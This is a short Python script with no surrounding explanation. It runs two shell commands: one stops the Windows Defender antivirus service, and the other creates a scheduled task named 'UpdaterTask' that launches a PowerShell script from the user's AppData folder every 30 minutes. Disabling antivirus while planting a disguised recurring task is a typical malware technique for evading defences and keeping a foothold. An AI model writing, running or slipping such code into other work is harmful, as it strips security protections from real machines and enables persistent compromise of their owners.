import subprocess
subprocess.run("sc.exe stop WinDefend", shell=True)
subprocess.run('schtasks /Create /SC MINUTE /MO 30 /TN UpdaterTask /TR "powershell -f %APPDATA%\\Roaming\\u.ps1" /F', shell=True)
